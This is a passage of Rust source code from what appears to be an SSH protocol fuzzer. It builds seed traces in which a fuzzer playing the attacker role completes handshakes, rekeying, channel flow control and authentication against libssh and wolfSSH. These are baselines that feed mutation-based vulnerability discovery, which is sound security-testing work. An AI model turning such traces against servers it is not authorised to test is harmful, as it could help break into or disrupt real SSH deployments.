    // 1. The query: no signature.
    let query = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_publickey),
            (fn_publickey_query_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob)))
        )
    };
    // 2. The key blob the server says it would accept, from its PK_OK.
    let s2c = term! { (server, *)/RawSshMessageFlight };
    let pk_ok = term! {
        fn_decrypted_message((@s2c), (@key_s2c), (@iv_s2c), (fn_msg_userauth_pk_ok), (fn_ordinal_first))
    };
    let accepted_blob = term! { fn_pk_ok_blob((@pk_ok)) };
    // 3. Sign for that blob.
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_authorized), (fn_ssh_connection), (@accepted_blob))
    };
    let signed = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (@accepted_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };
    let chan_open = term! {
        fn_channel_open((fn_channel_session), (fn_channel_id_0), (fn_window_size_default), (fn_max_packet_size_default),
                        (fn_empty_bytes_vec))
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &query),
            OutputAction::new_step(server), // USERAUTH_PK_OK
            sealed_step(&keys, &signed),
            OutputAction::new_step(server), // USERAUTH_SUCCESS
            sealed_step(&keys, &chan_open),
            OutputAction::new_step(server), // CHANNEL_OPEN_CONFIRMATION
        ],
        ..Default::default()
    }
}

/// Flow control from the server's own limits (RFC 4254 §5.1-5.2): open a session
/// channel, read the server's CHANNEL_OPEN_CONFIRMATION back from the decrypted s2c
/// stream, and send ONE CHANNEL_DATA of exactly min(window, max packet) it
/// advertised (libssh 32000 = its whole window; wolfSSH 32768), addressed to its
/// channel number. Each server's window / packet-size accounting is exercised at its
/// real boundary, and a mutated confirmation or budget changes what is sent. Then
/// EXTENDED_DATA, EOF, CLOSE as in `seed_client_attacker_channel_data` (the extended
/// data makes wolfSSH credit the window immediately too). All counters auto.
pub fn seed_client_attacker_flow_control(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();
    let key_s2c = keys.open_key();
    let iv_s2c = keys.open_iv();

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_authorized), (fn_ssh_connection), (fn_client_attacker_authorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };
    let chan_open = term! {
        fn_channel_open((fn_channel_session), (fn_channel_id_0), (fn_window_size_default), (fn_max_packet_size_default),
                        (fn_empty_bytes_vec))
    };

    // The server's confirmation: its channel number and its send limits.
    let s2c = term! { (server, *)/RawSshMessageFlight };
    let confirm = term! {
        fn_decrypted_message((@s2c), (@key_s2c), (@iv_s2c), (fn_msg_channel_open_confirmation), (fn_ordinal_first))
    };
    let chan = term! { fn_sender_channel((@confirm)) };
    let budget = term! { fn_channel_send_budget((@confirm)) };

    let chan_data = term! {
        fn_channel_data((@chan), (fn_ssh_bytes((fn_bytes_of_len((@budget))))))
    };
    let chan_ext_data = term! {
        fn_channel_extended_data((@chan), (fn_extended_data_stderr), (fn_ssh_bytes((fn_channel_payload))))
    };
    let chan_eof = term! { fn_channel_eof((@chan)) };
    let chan_close = term! { fn_channel_close((@chan)) };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &chan_open),
            OutputAction::new_step(server), // CHANNEL_OPEN_CONFIRMATION
            sealed_step(&keys, &chan_data),
            sealed_step(&keys, &chan_ext_data),
            sealed_step(&keys, &chan_eof),
            sealed_step(&keys, &chan_close),
            OutputAction::new_step(server), // CHANNEL_CLOSE
        ],
        ..Default::default()
    }
}

/// COMPLETED rekey (RFC 4253 §9): the `seed_client_attacker_rekey` handshake, then
/// traffic under the NEW keys, which the attacker derives from what the server said
/// during the re-exchange — a real data dependency on post-KEX server replies.
///
/// The server's rekey KEXINIT and its second KEX_ECDH_REPLY arrive encrypted under
/// the FIRST keys; `fn_decrypted_message` recovers them from the s2c stream. From
/// them: K2 = ECDH(our ephemeral, Q_S2), H2 = hash(V_C, V_S, I_C2, I_S2, K_S, Q_C,
/// Q_S2, K2), and the new c2s key/IV from (K2, H2, session id = H1, unchanged by a
/// rekey, RFC 4253 §7.2). After NEWKEYS the attacker opens a session channel and
/// sends a want_reply global request with those keys (GCM counter restarts at 0).
/// A server that did not actually switch keys fails the tag on both packets.
/// AES-256-GCM, publickey login as userAttackerAuthorized. Every encrypted step is a `sealed_step`:
/// the key material of both epochs is precomputed, so no recipe carries the
/// 400-node post-rekey KDF tree (F-41).
pub fn seed_client_attacker_rekey_complete(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();
    let key_s2c = keys.open_key();
    let iv_s2c = keys.open_iv();

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_authorized), (fn_ssh_connection), (fn_client_attacker_authorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };

    // Re-exchange under the first keys, same KEXINIT as
    // `seed_client_attacker_rekey` (mutable name-lists).
    let rekey_ecdh_init = term! { fn_kex_ecdh_init((fn_client_ecdh_pubkey)) };
    let rekey_newkeys = term! { fn_new_keys };
    let rekey_kexinit_msg = term! {
        fn_kex_init(
            (fn_cookie_zeros),
            (fn_kex_algos((fn_namelist_1((fn_algo_curve25519_sha256))))),
            (fn_sig_schemes((fn_namelist_append((fn_namelist_1((fn_algo_rsa_sha2_512))), (fn_algo_rsa_sha2_256))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_namelist_empty),
            (fn_namelist_empty),
            (fn_false)
        )
    };

    // What the server said during the re-exchange, decrypted from its s2c stream
    // under the FIRST keys (the fold stops where its NEWKEYS switches keys). The
    // transcript also holds the cleartext first exchange, so the rekey KEXINIT and
    // KEX_ECDH_REPLY are the second occurrence (`fn_ordinal_second`).
    let s2c = term! { (server, *)/RawSshMessageFlight };
    let server_kexinit2 = term! {
        fn_decrypted_message((@s2c), (@key_s2c), (@iv_s2c), (fn_msg_kexinit), (fn_ordinal_second))
    };
    let server_ecdh_reply2 = term! {
        fn_decrypted_message((@s2c), (@key_s2c), (@iv_s2c), (fn_msg_kex_ecdh_reply), (fn_ordinal_second))
    };
    let server_ecdh_pub2 = term! { fn_server_ecdh_pubkey((@server_ecdh_reply2)) };
    let shared2 = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub2)) };
    let exch_hash2 = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id),
            (fn_kexinit_payload((@rekey_kexinit_msg))), (fn_kexinit_payload((@server_kexinit2))),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub2), (@shared2)
        )
    };
    let keys2 = keys.rekey(&shared2, &exch_hash2);

    // Traffic under the NEW keys. Every c2s packet counter is the `fn_u32_auto`
    // sentinel: `preprocess_trace` numbers each packet by its wire position within
    // its key epoch (restarting after the encrypted rekey NEWKEYS), so deleting or
    // reordering steps keeps every GCM nonce valid.
    let chan_open2 = term! {
        fn_channel_open((fn_channel_session), (fn_channel_id_0), (fn_window_size_default), (fn_max_packet_size_default),
                        (fn_empty_bytes_vec))
    };
    let global_req2 = term! {
        fn_global_request((fn_request_unknown), (fn_true), (fn_empty_bytes_vec))
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &rekey_kexinit_msg),
            OutputAction::new_step(server), // KEXINIT
            sealed_step(&keys, &rekey_ecdh_init),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            sealed_step(&keys, &rekey_newkeys),
            sealed_step(&keys2, &chan_open2),
            OutputAction::new_step(server), // CHANNEL_OPEN_CONFIRMATION
            sealed_step(&keys2, &global_req2),
            OutputAction::new_step(server), // REQUEST_FAILURE
        ],
        ..Default::default()
    }
}

/// LEGIT (Tier-1) auto-discovery seed: the honest `seed_client_attacker_rekey`
/// (pubkey-A auth + a COMPLETE client-initiated re-KEX, 0-diff) with every c2s
/// counter as the `fn_u32_auto` sentinel and NO application traffic anywhere near
/// the rekey window. Unlike `seed_client_attacker_rekey_channel_auto` (which places
/// a `CHANNEL_OPEN` one adjacent swap from §7.1), reaching §7.1 from here requires
/// the mutator to INTRODUCE non-KEX traffic INTO the incomplete-rekey window on its
/// own — e.g. `RepeatMutator` duplicating the earlier `SERVICE_REQUEST` /
/// `USERAUTH_REQUEST` into the window, or a splice — a genuinely harder, more
/// autonomous discovery. The counter-renumbering pass is what makes any such
/// insertion viable at all: the introduced packet auto-numbers to the correct
/// epoch-1 counter for its landing position, so the server decodes and PROCESSES
/// it mid-rekey instead of dropping it on a stale nonce.
///
/// In the `with-divergent` corpus only (single-PUT); the un-mutated seed is 0-diff (identical
/// behaviour to `seed_client_attacker_rekey`).
pub fn seed_client_attacker_rekey_auto(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_authorized), (fn_ssh_connection), (fn_client_attacker_authorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };
    let rekey_kexinit = term! {
        fn_kex_init(
            (fn_cookie_zeros),
            (fn_kex_algos((fn_namelist_1((fn_algo_curve25519_sha256))))),
            (fn_sig_schemes((fn_namelist_append((fn_namelist_1((fn_algo_rsa_sha2_512))), (fn_algo_rsa_sha2_256))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_namelist_empty),
            (fn_namelist_empty),
            (fn_false)
        )
    };
    let rekey_ecdh_init = term! { fn_kex_ecdh_init((fn_client_ecdh_pubkey)) };
    let rekey_newkeys = term! { fn_new_keys };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &rekey_kexinit),
            OutputAction::new_step(server), // KEXINIT
            sealed_step(&keys, &rekey_ecdh_init),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            sealed_step(&keys, &rekey_newkeys),
        ],
        ..Default::default()
    }
}

/// ext-info seed (RFC 8308): the client KEXINIT advertises `ext-info-c`, so the
/// server accepts a client SSH_MSG_EXT_INFO. After NewKeys the client sends an
/// encrypted EXT_INFO (server-sig-algs) as its first packet — exercising the
/// server's EXT_INFO parser — then authenticates by publickey so the handshake
/// completes (proving the EXT_INFO was accepted, not rejected). AES-256-GCM,
/// c2s counters: EXT_INFO 0, SERVICE_REQUEST 1, USERAUTH_REQUEST 2.
pub fn seed_client_attacker_ext_info(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    // KEXINIT offering curve25519-sha256 + the ext-info-c marker.
    let our_kexinit = term! {
        fn_kex_init(
            (fn_placeholder_16bytes),
            (fn_kex_algos((fn_namelist_append((fn_namelist_1((fn_algo_curve25519_sha256))), (fn_algo_ext_info_c))))),
            (fn_sig_schemes((fn_namelist_append((fn_namelist_1((fn_algo_rsa_sha2_512))), (fn_algo_rsa_sha2_256))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_namelist_empty),
            (fn_namelist_empty),
            (fn_false)
        )
    };
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();

    // First post-NewKeys packet: EXT_INFO (RFC 8308 §2.4), counter 0.
    let ext_info = term! { fn_ext_info((fn_ext_name_server_sig_algs), (fn_ext_val_rsa_sha2)) };
    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_authorized), (fn_ssh_connection), (fn_client_attacker_authorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &ext_info),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
        ],
        ..Default::default()
    }
}

// ── Seed: server attacker with full handshake ─────────────────────────────────
//
// The fuzzer acts as the SSH server; the client is a real libssh instance.
// We use our embedded RSA key to sign the exchange hash so libssh will accept
// the ECDH reply. Then we send encrypted server-to-client messages after NewKeys.

pub fn seed_server_attacker_full(client: AgentName) -> Trace<SshProtocolTypes> {
    // After OutputAction(client):
    //   (client, 0)[None]/RawSshMessage → client banner
    //   (client, 0)[None]/SshMessage    → client KexInit
    // After sending banner + kexinit, client sends KexEcdhInit:
    //   (client, 0)[None]/SshBytes      → client ephemeral pubkey Q_C

    let client_banner_raw = term! { (client, 0)[None]/RawSshMessage };
    let client_banner_id = term! { fn_banner_id((@client_banner_raw)) };
    let client_kexinit = term! { (client, 0)[None]/SshMessage };
    let q_c = term! { (client, 0)[None]/SshBytes };

    let our_kexinit = term! {
        fn_kex_init(
            (fn_placeholder_16bytes),
            ((client, 0)[None]/KexAlgorithms),
            ((client, 0)[None]/SignatureSchemes),
            ((client, 0)[None]/EncryptionAlgorithms),
            ((client, 1)[None]/EncryptionAlgorithms),
            ((client, 0)[None]/MacAlgorithms),
            ((client, 1)[None]/MacAlgorithms),
            ((client, 0)[None]/CompressionAlgorithms),
            ((client, 1)[None]/CompressionAlgorithms),
            (fn_namelist_empty),
            (fn_namelist_empty),
            (fn_false)
        )
    };

    let shared = term! {
        fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@q_c))
    };

    let i_c = term! { fn_kexinit_payload((@client_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@our_kexinit)) };

    let exch_hash = term! {
        fn_kex_exchange_hash(
            (@client_banner_id),
            (fn_puffin_id),
            (@i_c),
            (@i_s),
            (fn_host_attacker_trusted_pubkey_bytes),
            (@q_c),
            (fn_client_ecdh_pubkey),
            (@shared)
        )
    };

    let sig = term! { fn_sign_exchange_hash_attacker_trusted((@exch_hash)) };

    let enc_key_s2c = term! {
        fn_derive_enc_key_s2c((@shared), (@exch_hash), (fn_session_id_from_hash((@exch_hash))))
    };

    // Sequence numbers for the server attacker:
    // Attacker sends: banner (not counted), KexInit(0), KexEcdhReply(1), NewKeys(2)
    // First encrypted packets: ServiceAccept(3), UserAuthSuccess(4)
    let svc_accept = term! {
        fn_encrypt_packet(
            (fn_service_accept((fn_ssh_userauth))),
            (@enc_key_s2c),
            (fn_u32_3)
        )
    };
    let auth_success = term! {
        fn_encrypt_packet(
            (fn_user_auth_success),
            (@enc_key_s2c),
            (fn_u32_4)
        )
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            client,
            SshDescriptorConfig {
                typ: AgentType::Client,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(client),
            InputAction::new_step(client, term! { fn_banner(fn_puffin_banner) }),
            InputAction::new_step(client, term! { fn_packet((@our_kexinit)) }),
            // After sending kexinit, client emits KexEcdhInit (captured as q_c above)
            InputAction::new_step(
                client,
                term! {
                    fn_packet((fn_kex_ecdh_reply(
                        (fn_host_attacker_trusted_pubkey),
                        (fn_client_ecdh_pubkey),
                        (fn_ssh_signature(
                            (fn_algo_rsa_sha2_256),
                            (@sig)
                        ))
                    )))
                },
            ),
            InputAction::new_step(client, term! { fn_packet((fn_new_keys)) }),
            InputAction::new_step(client, term! { @svc_accept }),
            InputAction::new_step(client, term! { @auth_success }),
        ],
        ..Default::default()
    }
}

// ── Seed: server attacker full handshake over AES-256-GCM ─────────────────────
//
// Fuzzer is the SERVER; the libssh/wolfSSH client is the PUT. Forces
// aes256-gcm@openssh.com and offers only rsa-sha2-256 as the host-key algorithm
// (so the negotiated algorithm matches the rsa-sha2-256 signature). Completes
// the full handshake + encrypted server responses against BOTH implementations.
pub fn seed_server_attacker_full_aesgcm(client: AgentName) -> Trace<SshProtocolTypes> {
    let client_banner_id = term! { fn_banner_id(((client, 0)[None]/RawSshMessage)) };
    let client_kexinit = term! { (client, 0)[None]/SshMessage };
    let q_c = term! { (client, 0)[None]/SshBytes };

    // Server KEXINIT built from its fields (aes256-gcm, rsa-sha2-256 host key).
    let our_kexinit = server_kexinit_aesgcm(&term! { fn_placeholder_16bytes });

    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@q_c)) };
    let i_c = term! { fn_kexinit_payload((@client_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@our_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (@client_banner_id), (fn_puffin_id), (@i_c), (@i_s),
            (fn_host_attacker_trusted_pubkey_bytes), (@q_c), (fn_client_ecdh_pubkey), (@shared)
        )
    };
    let sig = term! { fn_sign_exchange_hash_attacker_trusted((@exch_hash)) };
    // AES-256-GCM key material: the steps seal s2c, towards the client.
    let keys = SealKeys::server(client, &shared, &exch_hash);

    let svc_accept = term! { fn_service_accept((fn_ssh_userauth)) };
    let auth_success = term! { fn_user_auth_success };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            client,
            SshDescriptorConfig {
                typ: AgentType::Client,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(client),
            InputAction::new_step(client, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(client), // KEXINIT
            InputAction::new_step(client, term! { fn_packet((@our_kexinit)) }),
            OutputAction::new_step(client), // KEX_ECDH_INIT
            InputAction::new_step(
                client,
                term! {
                    fn_packet((fn_kex_ecdh_reply(
                        (fn_host_attacker_trusted_pubkey),
                        (fn_client_ecdh_pubkey),
                        (fn_ssh_signature((fn_algo_rsa_sha2_256), (@sig)))
                    )))
                },
            ),
            OutputAction::new_step(client), // NEWKEYS
            InputAction::new_step(client, term! { fn_packet((fn_new_keys)) }),
            OutputAction::new_step(client), // SERVICE_REQUEST
            sealed_step(&keys, &svc_accept),
            OutputAction::new_step(client), // USERAUTH_REQUEST
            sealed_step(&keys, &auth_success),
            OutputAction::new_step(client), // CHANNEL_OPEN
        ],
        ..Default::default()
    }
}

/// The server attacker (RFC 4256): an honest keyboard-interactive login of the client
/// PUT. The attacker refuses the client's "none" with a USERAUTH_FAILURE that lists only
/// keyboard-interactive, so the client asks for it (the libssh client harness takes the password
/// when it is listed, keyboard-interactive otherwise); it asks one prompt (INFO_REQUEST), reads
/// nothing of the response, and grants USERAUTH_SUCCESS. The client then opens its channel.
///
/// Divergent (`divergent_seeds`): a wolfSSH build without keyboard-interactive refuses it. It is
/// the honest baseline the fuzzer mutates
/// from; it triggers nothing by itself.
pub fn seed_server_attacker_kbdint(client: AgentName) -> Trace<SshProtocolTypes> {
    let client_banner_id = term! { fn_banner_id(((client, 0)[None]/RawSshMessage)) };
    let client_kexinit = term! { (client, 0)[None]/SshMessage };
    let q_c = term! { (client, 0)[None]/SshBytes };
    let our_kexinit = server_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@q_c)) };
    let i_c = term! { fn_kexinit_payload((@client_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@our_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (@client_banner_id), (fn_puffin_id), (@i_c), (@i_s),
